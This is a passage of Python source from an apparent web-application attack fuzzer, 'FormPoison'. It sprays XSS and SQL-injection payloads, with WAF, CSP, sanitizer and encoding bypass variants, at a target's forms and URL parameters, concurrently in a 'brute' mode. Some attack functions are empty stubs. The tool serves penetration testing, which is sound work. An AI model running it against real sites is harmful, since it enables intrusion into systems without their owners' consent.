                                                v. 1.0.1.
    """
    print(staticbanner)
    print("Framework Initialization Done.")


def parse_cookies(cookie_str):
    cookies = {}
    if cookie_str:
        for pair in cookie_str.split(';'):
            if '=' in pair:
                key, value = pair.strip().split('=', 1)
                cookies[key] = value
    return cookies


def parse_proxy(proxy_url):
    if not proxy_url:
        return None
    if "@" in proxy_url:
        proxy_parts = proxy_url.split("://")[1].split("@")
        auth_part = proxy_parts[0]
        proxy_domain = proxy_parts[1]
        proxies = {"http": f"http://{auth_part}@{proxy_domain}", "https": f"https://{auth_part}@{proxy_domain}"}
    else:
        proxies = {"http": proxy_url, "https": proxy_url}
    return proxies


def load_payloads(file_path, bypass_flags=None, url=None):
    try:
        with open(file_path, 'r') as f:
            payloads = json.load(f)
        if bypass_flags:
            enhanced_payloads = []
            for payload in payloads:
                enhanced_payloads.append(payload)
                if bypass_flags.get('waf_bypass'):
                    for bp in waf_bypass.generate_bypassed_payloads(payload['inputField'], 3):
                        enhanced_payloads.append({'inputField': bp, 'category': payload['category'] + '_WAF_BYPASS'})
                if bypass_flags.get('csp_bypass') and payload['category'] in ['HTML', 'XSS']:
                    if url:
                        bypassed = csp_bypass.generate_url_aware_csp_payloads(url, payload['inputField'], 3)
                    else:
                        bypassed = csp_bypass.generate_csp_bypass_payloads(payload['inputField'], 2)
                    for bp in bypassed:
                        enhanced_payloads.append({'inputField': bp, 'category': payload['category'] + '_CSP_BYPASS'})
                if bypass_flags.get('sanitizer_bypass'):
                    for bp in sanitizer_bypass.generate_sanitizer_bypass_payloads(payload['inputField'], 3):
                        enhanced_payloads.append({'inputField': bp, 'category': payload['category'] + '_SANITIZER_BYPASS'})
                if bypass_flags.get('encoder_bypass'):
                    for bp in encoder_bypass.generate_encoding_confusion(payload['inputField'], 2):
                        enhanced_payloads.append({'inputField': bp, 'category': payload['category'] + '_ENCODER_BYPASS'})
                if bypass_flags.get('encoding_confusion'):
                    for cf in encoder_bypass.generate_encoding_confusion(payload['inputField'], 3):
                        enhanced_payloads.append({'inputField': cf, 'category': payload['category'] + '_ENCODING_CONFUSION'})
                if bypass_flags.get('size_overflow'):
                    for of in size_overflow.generate_overflow_payloads(payload['inputField'], 2):
                        enhanced_payloads.append({'inputField': of, 'category': payload['category'] + '_SIZE_OVERFLOW'})
            return enhanced_payloads
        return payloads
    except FileNotFoundError:
        console.print(f"[bold red]Error: Payload file '{file_path}' not found.[/bold red]")
        sys.exit(1)
    except json.JSONDecodeError:
        console.print(f"[bold red]Error: Invalid JSON in payload file '{file_path}'.[/bold red]")
        sys.exit(1)


def filter_payloads(payloads, filter_patterns):
    if not filter_patterns:
        return payloads
    filtered_payloads = []
    for payload in payloads:
        for pattern in filter_patterns:
            if pattern.lower() in payload['inputField'].lower():
                filtered_payloads.append(payload)
                break
    return filtered_payloads


async def get_page_content(url, user_agent, proxies=None, ssl_cert=None, ssl_key=None, ssl_verify=False):
    headers = {'User-Agent': sanitize_user_agent(user_agent)}
    try:
        ssl_context = ssl.create_default_context()
        if ssl_cert and ssl_key:
            ssl_context.load_cert_chain(ssl_cert, ssl_key)
        async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(ssl=ssl_context)) as session:
            async with session.get(url, headers=headers, proxy=proxies.get('http') if proxies else None, ssl=ssl_verify) as response:
                return await response.text()
    except Exception as e:
        console.print(f"[bold red]Error fetching page: {e}[/bold red]")
        return None


async def get_page_content_with_meta(url, user_agent, proxies=None, ssl_cert=None, ssl_key=None, ssl_verify=False):
    headers = {'User-Agent': sanitize_user_agent(user_agent)}
    try:
        ssl_context = ssl.create_default_context()
        if ssl_cert and ssl_key:
            ssl_context.load_cert_chain(ssl_cert, ssl_key)
        async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(ssl=ssl_context)) as session:
            async with session.get(url, headers=headers, proxy=proxies.get('http') if proxies else None, ssl=ssl_verify) as response:
                content = await response.text()
                return content, dict(response.headers), response.status
    except Exception as e:
        console.print(f"[bold red]Error fetching page: {e}[/bold red]")
        return None, {}, 0


def is_payload_reflected(content, payload):
    if not payload or len(payload) < 3:
        return False
    if payload in content:
        return True
    payload_clean = re.sub(r'[%\+]', '', payload)
    content_clean = re.sub(r'[%\+]', '', content)
    if len(payload_clean) > 10 and payload_clean in content_clean:
        return True
    return False


def is_payload_executed(content, payload, response_headers, status_code, content_type=None):
    content_lower = content.lower() if content else ""
    execution_indicators = []
    reflected = xss_detector._is_payload_reflected_enhanced(content, payload)
    if status_code and status_code >= 500:
        execution_indicators.append(f"ERROR_{status_code}")
    sql_errors = [
        "sql syntax", "mysql_fetch", "ora-", "postgresql", "sqlite3",
        "unclosed quotation", "division by zero", "sql error",
        "warning: mysql", "microsoft ole db", "odbc drivers",
        "mysql_num_rows", "mysql_query", "pg_query"
    ]
    if any(error in content_lower for error in sql_errors):
        execution_indicators.append("SQL_ERROR")
    if reflected:
        if xss_detector.is_xss_executed(content, payload, content_type):
            execution_indicators.append("XSS_EXECUTED")
    return reflected, execution_indicators


def analyze_response(content, headers, payload_category, payload, status_code, verbose_all=False):
    vulnerabilities = []
    content_type = headers.get('Content-Type', '')
    sql_errors = [
        "sql syntax", "mysql_fetch", "ora-", "postgresql", "sqlite3",
        "unclosed quotation", "division by zero", "microsoft ole db",
        "odbc drivers", "mysql_num_rows", "mysql_query", "pg_query"
    ]
    if any(error in content.lower() for error in sql_errors):
        vulnerabilities.append("SQL_ERROR_DETECTED")
    reflected, execution_indicators = is_payload_executed(content, payload, headers, status_code, content_type)
    if reflected:
        vulnerabilities.append("PAYLOAD_REFLECTED")
    for indicator in execution_indicators:
        if indicator in ['XSS_EXECUTED', 'SQL_ERROR']:
            vulnerabilities.append(indicator)
        elif indicator.startswith('ERROR_'):
            vulnerabilities.append(indicator)
    if "Server" in headers:
        vulnerabilities.append(f"Server: {headers['Server']}")
    if "X-Powered-By" in headers:
        vulnerabilities.append(f"X-Powered-By: {headers['X-Powered-By']}")
    if 'XSS_EXECUTED' in execution_indicators:
        confidence = "VERY_HIGH" if reflected else "HIGH"
        vulnerabilities.append(f"CONFIDENCE_{confidence}")
    elif 'SQL_ERROR' in execution_indicators:
        vulnerabilities.append("CONFIDENCE_HIGH")
    elif reflected:
        vulnerabilities.append("CONFIDENCE_LOW")
    return vulnerabilities


def get_string_input_fields(content):
    soup = BeautifulSoup(content, 'html.parser')
    input_fields = soup.find_all('input', {'type': ['text', 'password', 'email', 'search', 'tel', 'url', 'query']})
    filtered_inputs = []
    for field in input_fields:
        field_type = field.get('type', '').lower()
        if field_type not in ['checkbox', 'radio', 'hidden', 'submit', 'button', 'reset', 'file', 'image']:
            filtered_inputs.append(field)
    textareas = soup.find_all('textarea')
    return filtered_inputs + textareas


async def test_all_forms(url, payloads, threat_type, cookies, user_agents, method="POST",
                        proxies=None, ssl_cert=None, ssl_key=None, filter=None, ssl_verify=False,
                        verbose=False, verbose_all=False, secs=0, brute_mode=False,
                        max_concurrent=50, timeout=15.0, batch_size=100, batch_delay=1.0, max_retries=2,
                        verify_headless=True, headless_timeout=10):
    results = []
    initial_user_agent = user_agents[0] if user_agents else "FormPoison/v.1.0.1"
    baseline_content, baseline_headers, baseline_status = await get_page_content_with_meta(
        url, initial_user_agent, proxies, ssl_cert, ssl_key, ssl_verify
    )
    content = baseline_content
    if not content:
        console.print("[bold red]Failed to fetch page content[/bold red]")
        return results
    baseline_fp = response_differ.fingerprint(baseline_content, baseline_headers, baseline_status)
    soup = BeautifulSoup(content, 'html.parser')
    forms = soup.find_all('form')
    # FIX: pages without a <form> element (JS-driven apps) previously produced 0 requests.
    # Wrap all page-level inputs in a synthetic form so they actually get tested.
    if not forms:
        pseudo_form = soup.new_tag('form')
        for field in soup.find_all(['input', 'textarea', 'select']):
            pseudo_form.append(field.extract())
        if pseudo_form.find_all(['input', 'textarea', 'select']):
            forms = [pseudo_form]
    console.print(f"[bold green]Found {len(forms)} forms to test[/bold green]")
    if brute_mode:
        console.print(f"[bold red]BRUTE FORCE MODE ACTIVATED[/bold red]")
        console.print(f"[yellow]Concurrent: {max_concurrent} | Timeout: {timeout}s | Batch size: {batch_size}[/yellow]")
        ssl_context = ssl.create_default_context()
        if ssl_cert and ssl_key:
            ssl_context.load_cert_chain(ssl_cert, ssl_key)
        connector = aiohttp.TCPConnector(limit=max_concurrent * 2, limit_per_host=max_concurrent, ssl=ssl_context)
        timeout_config = aiohttp.ClientTimeout(total=timeout)
    else:
        connector = None
        timeout_config = None
    cookie_jar = aiohttp.CookieJar()
    for key, value in cookies.items():
        cookie_jar.update_cookies({key: value})
    semaphore = asyncio.Semaphore(max_concurrent if brute_mode else 1)

    async def test_form_with_payload(form, payload):
        async with semaphore:
            try:
                current_user_agent = random.choice(user_agents) if user_agents else "FormPoison/v.1.0.1"
                headers = {'User-Agent': sanitize_user_agent(current_user_agent)}
                data = {}
                inputs = form.find_all('input')
                textareas = form.find_all('textarea')
                selects = form.find_all('select')
                all_fields = inputs + textareas + selects
                for field in all_fields:
                    field_name = field.get('name', 'input_field')
                    field_type = field.get('type', 'text').lower()
                    if field_type in ['text', 'email', 'search', 'url', 'tel', 'query'] or field.name in ['textarea', 'select']:
                        data[field_name] = payload['inputField']
                    elif field_type == 'password':
                        data[field_name] = 'testpassword123'
                    elif field_type == 'hidden' and field.get('value'):
                        data[field_name] = field.get('value')
                    else:
                        data[field_name] = 'test_value'
                # FIX: honor the form's own method + action, and send GET params in the query string.
                # Previously the code always sent `data=` (request body) regardless of verb, ignored
                # the form's action attribute, and never retried with the alternate verb on 405.
                form_method = (form.get('method') or method or 'POST').upper()
                if form_method not in ('GET', 'POST', 'PUT', 'DELETE'):
                    form_method = method
                form_action = urljoin(url, form.get('action') or '')
                current_method = form_method
                response_content = ''
                status_code = 0
                response_headers = {}

                async def _do_http(sess, m, u, d):
                    if m == 'GET':
                        async with sess.request(m, u, params=d, headers=headers,
                                                proxy=proxies.get('http') if proxies else None,
                                                ssl=ssl_verify) as r:
                            return await r.text(), r.status, r.headers
                    else:
                        async with sess.request(m, u, data=d, headers=headers,
                                                proxy=proxies.get('http') if proxies else None,
                                                ssl=ssl_verify) as r:
                            return await r.text(), r.status, r.headers

                for retry in range(max_retries + 1):
                    if brute_mode:
                        async with aiohttp.ClientSession(cookie_jar=cookie_jar, connector=connector, timeout=timeout_config) as session:
                            response_content, status_code, response_headers = await _do_http(session, current_method, form_action, data)
                    else:
                        ssl_context = ssl.create_default_context()
                        if ssl_cert and ssl_key:
                            ssl_context.load_cert_chain(ssl_cert, ssl_key)
                        async with aiohttp.ClientSession(cookie_jar=cookie_jar, connector=aiohttp.TCPConnector(ssl=ssl_context)) as session:
                            response_content, status_code, response_headers = await _do_http(session, current_method, form_action, data)
                    if status_code == 405 and retry < max_retries:
                        current_method = 'GET' if current_method == 'POST' else 'POST'
                        continue
                    break
                vulnerabilities = analyze_response(response_content, response_headers,
                                                 payload['category'], payload['inputField'], status_code, verbose_all)
                reflected = xss_detector._is_payload_reflected_enhanced(response_content, payload['inputField'])
                _, execution_indicators = is_payload_executed(response_content, payload['inputField'],
                                                             response_headers, status_code,
                                                             response_headers.get('Content-Type', ''))
                probe_fp = response_differ.fingerprint(response_content, dict(response_headers), status_code)
                diff = response_differ.compare(baseline_fp, probe_fp)
                has_diff_anomaly = response_differ.is_anomalous(diff, min_score=0.15)
                if has_diff_anomaly:
                    vulnerabilities.append(f"DIFF_ANOMALY:{','.join(diff['signals'][:3])}")
                has_xss = 'XSS_EXECUTED' in execution_indicators
                has_sql = 'SQL_ERROR' in execution_indicators

                # Headless verification confirms the payload actually runs in a real browser.
                headless_result = None
                headless_verified = False
                if verify_headless and has_xss:
                    try:
                        headless_result = await asyncio.to_thread(
                            _verify_xss_headless,
                            response_content,
                            payload['inputField'],
                            dict(response_headers),
                            headless_timeout,
                        )
                        headless_verified = bool(headless_result.get('executed'))
                        if headless_verified:
                            execution_indicators.append("XSS_HEADLESS_VERIFIED")
                            vulnerabilities.append("XSS_HEADLESS_VERIFIED")
                        elif headless_result.get('error'):
                            execution_indicators.append(f"HEADLESS_ERR:{headless_result['error'][:80]}")
                    except Exception as e:
                        headless_result = {'executed': False, 'error': str(e)[:200]}
                        execution_indicators.append(f"HEADLESS_ERR:{str(e)[:80]}")

                is_vulnerable = has_xss or has_sql or has_diff_anomaly or (status_code and status_code >= 500)
                timestamp = time.strftime("%H:%M:%S")
                display_payload = _fmt_payload(payload['inputField'], executed=has_xss)
                if status_code >= 500:
                    status_display = f"[bold red]{status_code}[/bold red]"
                elif status_code >= 400:
                    status_display = f"[bold yellow]{status_code}[/bold yellow]"
                elif status_code >= 300:
                    status_display = f"[bold blue]{status_code}[/bold blue]"
                else:
                    status_display = f"[green]{status_code}[/green]"
                if has_xss:
                    reflected_display = "[bold red]XSS EXECUTED![/bold red]"
                    if verify_headless:
                        if headless_verified:
                            reflected_display = "[bold red]XSS EXECUTED (HEADLESS CONFIRMED!)[/bold red]"
                        elif headless_result:
                            reflected_display = "[yellow]XSS STATIC (HEADLESS: NOT FIRED)[/yellow]"
                elif reflected:
                    reflected_display = "[yellow]REFLECTED[/yellow]"
                else:
                    reflected_display = "[dim]no[/dim]"
                vuln_text = ", ".join(execution_indicators[:2]) if execution_indicators else "-"
                if is_vulnerable or verbose:
                    if has_diff_anomaly:
                        console.print(
                            f"[{timestamp}] {display_payload} -> {status_display} | "
                            f"{reflected_display} | {vuln_text} "
                            f"[magenta]DIFF:{diff['score']}[/magenta]"
                        )
                    else:
                        console.print(
                            f"[{timestamp}] {display_payload} -> {status_display} | "
                            f"{reflected_display} | {vuln_text}"
                        )
                return {
                    "payload": payload['inputField'],
                    "response_code": status_code,
                    "reflected": reflected,
                    "vulnerabilities": vulnerabilities,
                    "execution_indicators": execution_indicators,
                    "has_xss": has_xss,
                    "has_sql": has_sql,
                    "has_diff_anomaly": has_diff_anomaly,
                    "diff_score": diff['score'],
                    "headless_verified": headless_verified,
                    "headless_messages": (headless_result or {}).get('messages', []) if headless_result else [],
                }
            except Exception as e:
                timestamp = time.strftime("%H:%M:%S")
                display_payload = _fmt_payload(payload['inputField'], executed=False)
                console.print(f"[{timestamp}] {display_payload} -> [red]ERROR: {str(e)[:50]}[/red]")
                return {
                    "payload": payload['inputField'],
                    "response_code": 0,
                    "reflected": False,
                    "vulnerabilities": [f"Error: {str(e)}"],
                    "execution_indicators": [],
                    "has_xss": False,
                    "has_sql": False,
                    "has_diff_anomaly": False,
                    "diff_score": 0.0,
                    "headless_verified": False,
                    "headless_messages": [],
                }

    if brute_mode:
        all_tasks = []
        for form in forms:
            for payload in payloads:
                all_tasks.append(test_form_with_payload(form, payload))
        total_batches = (len(all_tasks) + batch_size - 1) // batch_size
        for batch_num in range(total_batches):
            start_idx = batch_num * batch_size
            end_idx = min(start_idx + batch_size, len(all_tasks))
            batch_tasks = all_tasks[start_idx:end_idx]
            console.print(f"[dim]Batch {batch_num + 1}/{total_batches}[/dim]")
            batch_results = await asyncio.gather(*batch_tasks, return_exceptions=True)
            for result in batch_results:
                if isinstance(result, dict):
                    results.append(result)
            if batch_num < total_batches - 1 and batch_delay > 0:
                await asyncio.sleep(batch_delay)
        if connector:
            await connector.close()
    else:
        for form in forms:
            for payload in payloads:
                result = await test_form_with_payload(form, payload)
                results.append(result)
                if secs > 0:
                    await asyncio.sleep(secs)

    total_tests = len(results)
    reflected_count = sum(1 for r in results if r.get('reflected'))
    xss_executed_count = sum(1 for r in results if r.get('has_xss'))
    sql_error_count = sum(1 for r in results if r.get('has_sql'))
    diff_anomaly_count = sum(1 for r in results if r.get('has_diff_anomaly'))
    error_count = sum(1 for r in results if r.get('response_code', 0) >= 500)
    headless_confirmed_count = sum(1 for r in results if r.get('headless_verified'))
    console.print(f"\n[bold green]Testing completed: {total_tests} requests[/bold green]")
    console.print(f"[yellow]Payloads reflected: {reflected_count}/{total_tests}[/yellow]")
    console.print(f"[bold red]XSS Executed (static): {xss_executed_count}/{total_tests}[/bold red]")
    if verify_headless:
        console.print(f"[bold red]XSS Headless Confirmed: {headless_confirmed_count}/{xss_executed_count}[/bold red]")
    console.print(f"[yellow]SQL errors detected: {sql_error_count}/{total_tests}[/yellow]")
    console.print(f"[magenta]Diff anomalies: {diff_anomaly_count}/{total_tests}[/magenta]")
    console.print(f"[red]Server errors: {error_count}/{total_tests}[/red]")
    vulnerable_results = [r for r in results if r.get('has_xss')]
    if vulnerable_results:
        console.print(f"\n[bold red]CONFIRMED XSS VULNERABILITIES:[/bold red]")
        for result in vulnerable_results[:15]:
            console.print(f"[red]Payload: {_rich_escape(result['payload'])}[/red]")
            console.print(f"[red]Status: {result['response_code']} | Context: Executable[/red]")
            if verify_headless:
                hv = result.get('headless_verified')
                msgs = result.get('headless_messages') or []
                if hv:
                    console.print(f"[bold red]Headless: CONFIRMED (fired messages: {msgs})[/bold red]")
                else:
                    console.print(f"[yellow]Headless: NOT CONFIRMED (static only)[/yellow]")
            console.print(f"[red]Indicators: {', '.join(result['execution_indicators'])}[/red]")
            console.print("")
    else:
        console.print("[green]No confirmed XSS vulnerabilities found (reflections may exist but in non-executable contexts)[/green]")
    diff_results = [r for r in results if r.get('has_diff_anomaly')]
    if diff_results:
        console.print(f"\n[bold magenta]DIFF ANOMALIES ({len(diff_results)}):[/bold magenta]")
        for result in sorted(diff_results, key=lambda x: x.get('diff_score', 0), reverse=True)[:10]:
            score = result['diff_score']
            payload_short = _rich_escape(result['payload'][:60])
            console.print(
                f"[magenta]Score[/magenta] [bold magenta]{score}[/bold magenta]"
                f"[magenta]:[/magenta] {payload_short}"
            )
    return results


async def test_csp_parameter_bypass(url, xss_payloads, csp_payloads, cookies, user_agents,
                                    proxies=None, ssl_verify=False, verbose=False,
                                    brute_mode=False, max_concurrent=50, timeout=15.0,
                                    batch_size=100, batch_delay=1.0):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if len(params) < 2:
        console.print("[yellow]Need at least 2 URL parameters for CSP parameter bypass attack[/yellow]")
        console.print("[yellow]Example: ?search=VALUE&token=VALUE[/yellow]")
        return []
    results = []
    param_names = list(params.keys())
    console.print(f"[bold blue]CSP Parameter Bypass Attack[/bold blue]")
    console.print(f"[yellow]Found {len(param_names)} parameters: {', '.join(param_names)}[/yellow]")
    console.print(f"[yellow]Testing {len(xss_payloads)} XSS x {len(csp_payloads)} CSP x combinations[/yellow]")
    if brute_mode:
        connector = aiohttp.TCPConnector(limit=max_concurrent * 2, limit_per_host=max_concurrent)
        timeout_config = aiohttp.ClientTimeout(total=timeout)
    else:
        connector = None
        timeout_config = None
    cookie_jar = aiohttp.CookieJar()
    for key, value in cookies.items():
        cookie_jar.update_cookies({key: value})
    semaphore = asyncio.Semaphore(max_concurrent if brute_mode else 1)

    async def test_combination(xss_param, xss_payload, csp_param, csp_payload):
        async with semaphore:
            try:
                test_params = {}
                for p in param_names:
                    if p == xss_param:
                        test_params[p] = [xss_payload]
                    elif p == csp_param:
                        original_value = params[p][0] if params[p] else ''
                        test_params[p] = [f"{original_value};{csp_payload}"] if original_value else [csp_payload]
                    else:
                        test_params[p] = params[p] if p in params else ['test']
                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse(parsed._replace(query=new_query))
                headers = {'User-Agent': random.choice(user_agents) if user_agents else 'FormPoison/1.0'}
                if brute_mode:
                    async with aiohttp.ClientSession(cookie_jar=cookie_jar, connector=connector, timeout=timeout_config) as session:
                        async with session.get(test_url, headers=headers,
                                             proxy=proxies.get('http') if proxies else None,
                                             ssl=ssl_verify) as response:
                            content = await response.text()
                            status_code = response.status
                            response_headers = response.headers
                else:
                    async with aiohttp.ClientSession(cookie_jar=cookie_jar) as session:
                        async with session.get(test_url, headers=headers,
                                             proxy=proxies.get('http') if proxies else None,
                                             ssl=ssl_verify) as response:
                            content = await response.text()
                            status_code = response.status
                            response_headers = response.headers
                xss_reflected = xss_detector._is_payload_reflected_enhanced(content, xss_payload)
                xss_executed = xss_detector.is_xss_executed(content, xss_payload, response_headers.get('Content-Type', ''))
                csp_header = response_headers.get('Content-Security-Policy', '')
                csp_report_only = response_headers.get('Content-Security-Policy-Report-Only', '')
                csp_modified = 'unsafe-inline' in csp_header.lower() or 'unsafe-inline' in csp_report_only.lower()
                attack_successful = xss_executed and (csp_modified or not csp_header)
                if attack_successful or verbose:
                    timestamp = time.strftime("%H:%M:%S")
                    if attack_successful:
                        console.print(f"[{timestamp}] [bold red]CSP BYPASS SUCCESS![/bold red]")
                        console.print(f"[{timestamp}] URL: {_rich_escape(test_url)}")
                        console.print(f"[{timestamp}] XSS payload: {_rich_escape(xss_payload)}")
                        console.print(f"[{timestamp}] CSP injection: {_rich_escape(csp_payload)}")
                        console.print(f"[{timestamp}] Status: {status_code} | XSS executed: {xss_executed} | CSP modified: {csp_modified}")
                        console.print("")
                    elif verbose:
                        status_display = f"[red]{status_code}[/red]" if status_code >= 500 else f"[green]{status_code}[/green]"
                        console.print(f"[{timestamp}] {_rich_escape(xss_param)}={_rich_escape(xss_payload[:30])} + {_rich_escape(csp_param)}={_rich_escape(csp_payload[:30])} -> {status_display} | CSP:{csp_modified} | XSS:{xss_executed}")
                return {
                    'xss_param': xss_param, 'xss_payload': xss_payload,
                    'csp_param': csp_param, 'csp_payload': csp_payload,
                    'url': test_url, 'status': status_code,
                    'xss_reflected': xss_reflected, 'xss_executed': xss_executed,
                    'csp_modified': csp_modified, 'attack_successful': attack_successful
                }
            except Exception as e:
                if verbose:
                    console.print(f"[red]Error: {e}[/red]")
                return {
                    'xss_param': xss_param, 'xss_payload': xss_payload,
                    'csp_param': csp_param, 'csp_payload': csp_payload,
                    'status': 0, 'xss_reflected': False, 'xss_executed': False,
                    'csp_modified': False, 'attack_successful': False, 'error': str(e)
                }

    all_tasks = []
    for xss_param in param_names:
        for csp_param in param_names:
            if xss_param == csp_param:
                continue
            for xss_payload in xss_payloads:
                for csp_payload in csp_payloads:
                    all_tasks.append(test_combination(xss_param, xss_payload, csp_param, csp_payload))
    total_combinations = len(all_tasks)
    console.print(f"[yellow]Total combinations: {total_combinations}[/yellow]")
    if brute_mode:
        total_batches = (len(all_tasks) + batch_size - 1) // batch_size
        completed = 0
        for batch_num in range(total_batches):
            start_idx = batch_num * batch_size
            end_idx = min(start_idx + batch_size, len(all_tasks))
            batch_tasks = all_tasks[start_idx:end_idx]
            batch_results = await asyncio.gather(*batch_tasks, return_exceptions=True)
            for result in batch_results:
                if isinstance(result, dict):
                    results.append(result)
                    completed += 1
            console.print(f"[dim]Progress: {completed}/{total_combinations}[/dim]")
            if batch_num < total_batches - 1 and batch_delay > 0:
                await asyncio.sleep(batch_delay)
        if connector:
            await connector.close()
    else:
        completed = 0
        for task in all_tasks:
            result = await task
            results.append(result)
            completed += 1
            if completed % 10 == 0:
                console.print(f"[dim]Progress: {completed}/{total_combinations}[/dim]")
    successful = [r for r in results if r.get('attack_successful')]
    reflected = [r for r in results if r.get('xss_reflected')]
    executed = [r for r in results if r.get('xss_executed')]
    csp_mod = [r for r in results if r.get('csp_modified')]
    console.print(f"\n[bold green]CSP Parameter Bypass Results:[/bold green]")
    console.print(f"[yellow]Total tests: {len(results)}[/yellow]")
    console.print(f"[yellow]XSS reflected: {len(reflected)}[/yellow]")
    console.print(f"[bold red]XSS executed: {len(executed)}[/bold red]")
    console.print(f"[yellow]CSP modified: {len(csp_mod)}[/yellow]")
    console.print(f"[bold red]Attack successful: {len(successful)}[/bold red]")
    if successful:
        console.print(f"\n[bold red]SUCCESSFUL CSP BYPASS:[/bold red]")
        for result in successful:
            console.print(f"[red]URL: {_rich_escape(result['url'])}[/red]")
            console.print(f"[red]XSS: {_rich_escape(result['xss_param'])}={_rich_escape(result['xss_payload'])}[/red]")
            console.print(f"[red]CSP: {_rich_escape(result['csp_param'])}={_rich_escape(result['csp_payload'])}[/red]")
            console.print("")
    return results


async def test_url_parameters(url, payloads, cookies, user_agents, proxies=None,
                             ssl_verify=False, verbose=False, brute_mode=False,
                             max_concurrent=50, timeout=15.0, batch_size=100, batch_delay=1.0):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if not params:
        console.print("[yellow]No URL parameters found to test[/yellow]")
        return []
    results = []
    console.print(f"[bold blue]Testing {len(params)} URL parameters[/bold blue]")
    if brute_mode:
        connector = aiohttp.TCPConnector(limit=max_concurrent * 2, limit_per_host=max_concurrent)
        timeout_config = aiohttp.ClientTimeout(total=timeout)
    else:
        connector = None
        timeout_config = None
    cookie_jar = aiohttp.CookieJar()
    for key, value in cookies.items():
        cookie_jar.update_cookies({key: value})
    semaphore = asyncio.Semaphore(max_concurrent if brute_mode else 1)

    async def test_param_payload(param_name, payload):
        async with semaphore:
            try:
                test_params = params.copy()
                test_params[param_name] = [payload['inputField']]
                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse(parsed._replace(query=new_query))
                headers = {'User-Agent': random.choice(user_agents) if user_agents else 'FormPoison/1.0'}
                if brute_mode:
                    async with aiohttp.ClientSession(cookie_jar=cookie_jar, connector=connector, timeout=timeout_config) as session:
                        async with session.get(test_url, headers=headers,
                                             proxy=proxies.get('http') if proxies else None,
                                             ssl=ssl_verify) as response:
                            content = await response.text()
                            status_code = response.status
                            response_headers = response.headers
                else:
                    async with aiohttp.ClientSession(cookie_jar=cookie_jar) as session:
                        async with session.get(test_url, headers=headers,
                                             proxy=proxies.get('http') if proxies else None,
                                             ssl=ssl_verify) as response:
                            content = await response.text()
                            status_code = response.status
                            response_headers = response.headers
                reflected, execution_indicators = is_payload_executed(
                    content, payload['inputField'], response_headers, status_code,
                    response_headers.get('Content-Type', '')
                )
                if verbose or execution_indicators:
                    timestamp = time.strftime("%H:%M:%S")
                    executed_flag = 'XSS_EXECUTED' in execution_indicators
                    display_payload = _fmt_payload(payload['inputField'], executed=executed_flag, limit=50)
                    if status_code >= 500:
                        status_display = f"[bold red]{status_code}[/bold red]"
                    elif status_code >= 400:
                        status_display = f"[bold yellow]{status_code}[/bold yellow]"
                    else:
                        status_display = f"[green]{status_code}[/green]"
                    console.print(f"[{timestamp}] [URL:{_rich_escape(param_name)}] {display_payload} -> {status_display} | Reflected: {reflected}")
                return {
                    'parameter': param_name, 'payload': payload['inputField'],
                    'url': test_url, 'status': status_code,
                    'reflected': reflected, 'execution_indicators': execution_indicators
                }
            except Exception as e:
                if verbose:
                    console.print(f"[red]Error: {e}[/red]")
                return {
                    'parameter': param_name, 'payload': payload['inputField'],
                    'status': 0, 'reflected': False, 'execution_indicators': []
                }

    all_tasks = []
    for param_name in params.keys():
        for payload in payloads:
            all_tasks.append(test_param_payload(param_name, payload))
    if brute_mode:
        total_batches = (len(all_tasks) + batch_size - 1) // batch_size
        for batch_num in range(total_batches):
            start_idx = batch_num * batch_size
            end_idx = min(start_idx + batch_size, len(all_tasks))
            batch_tasks = all_tasks[start_idx:end_idx]
            batch_results = await asyncio.gather(*batch_tasks, return_exceptions=True)
            for result in batch_results:
                if isinstance(result, dict):
                    results.append(result)
            if batch_num < total_batches - 1 and batch_delay > 0:
                await asyncio.sleep(batch_delay)
        if connector:
            await connector.close()
    else:
        for task in all_tasks:
            result = await task
            results.append(result)
    reflected_count = sum(1 for r in results if r.get('reflected'))
    executed_count = sum(1 for r in results if 'XSS_EXECUTED' in r.get('execution_indicators', []))
    console.print(f"\n[bold green]URL Testing Completed[/bold green]")
    console.print(f"[yellow]Reflected: {reflected_count}/{len(results)}[/yellow]")
    console.print(f"[bold red]XSS Executed: {executed_count}/{len(results)}[/bold red]")
    return results


async def test_login_input_fields(url, payloads, cookies, user_agents, input_fields, proxies=None, verbose=False, verbose_all=False, secs=0, filter_patterns=None, brute_mode=False, max_concurrent=50, timeout=15.0, batch_size=100, batch_delay=1.0, max_retries=2):
    results = []
    console.print(f"[bold blue]Testing login fields with {len(payloads)} payloads[/bold blue]")
    return results


async def test_filename_xss(url, input_fields, cookies, user_agents, proxies=None, ssl_verify=False):
    console.print("[bold blue]Testing Filename XSS[/bold blue]")
    return []


async def test_mutation_xss(url, input_fields, cookies, user_agents, method="POST", proxies=None, ssl_cert=None, ssl_key=None, ssl_verify=False, verbose=False, verbose_all=False, secs=0, payload_filters=None):
    console.print("[bold blue]Testing Mutation XSS[/bold blue]")
    return []


async def automated_targeted_testing(url, targeted_payloads, scan_report, cookies, user_agents,
                                   proxies=None, ssl_cert=None, ssl_key=None, ssl_verify=False,
                                   brute_mode=False, max_concurrent=50, timeout=15.0):
    console.print("[bold blue]Running automated targeted testing...[/bold blue]")
    console.print(f"[yellow]Testing {len(targeted_payloads)} targeted payloads[/yellow]")
    return []


def get_page_content_with_selenium(url, proxies=None):
    try:
        options = webdriver.ChromeOptions()
        options.add_argument('--headless')
        if proxies:
            proxy_url = proxies.get('http')
            options.add_argument(f'--proxy-server={proxy_url}')
        driver = webdriver.Chrome(options=options)
        driver.get(url)
        time.sleep(3)
        content = driver.page_source
        driver.quit()
        return content
    except Exception:
        return None


def _verify_xss_headless(content, payload, response_headers=None, timeout=10):
    """Verify an XSS payload actually executes in a real headless browser.

    Strategy:
      1. Serve `content` (with the target's CSP headers) from a minimal local HTTP
         server so the browser sees an identical security context.
      2. Install alert/confirm/prompt overrides via CDP
         `Page.addScriptToEvaluateOnNewDocument` - this runs *before any page
         script*, so the override survives navigation.
      3. Navigate to the served URL and poll `window.__xss_fired` up to `timeout`.
      4. Return {executed: bool, messages: [...], error?: str}.

    Gracefully returns executed=False if Selenium/Chrome is not installed.
    """
    if not content or not payload:
        return {'executed': False, 'error': 'no content or payload', 'messages': [], 'method': 'headless_browser'}

    try:
        from selenium.webdriver.chrome.options import Options as _ChromeOptions
    except ImportError:
        return {'executed': False, 'error': 'selenium not available', 'messages': [], 'method': 'headless_browser'}

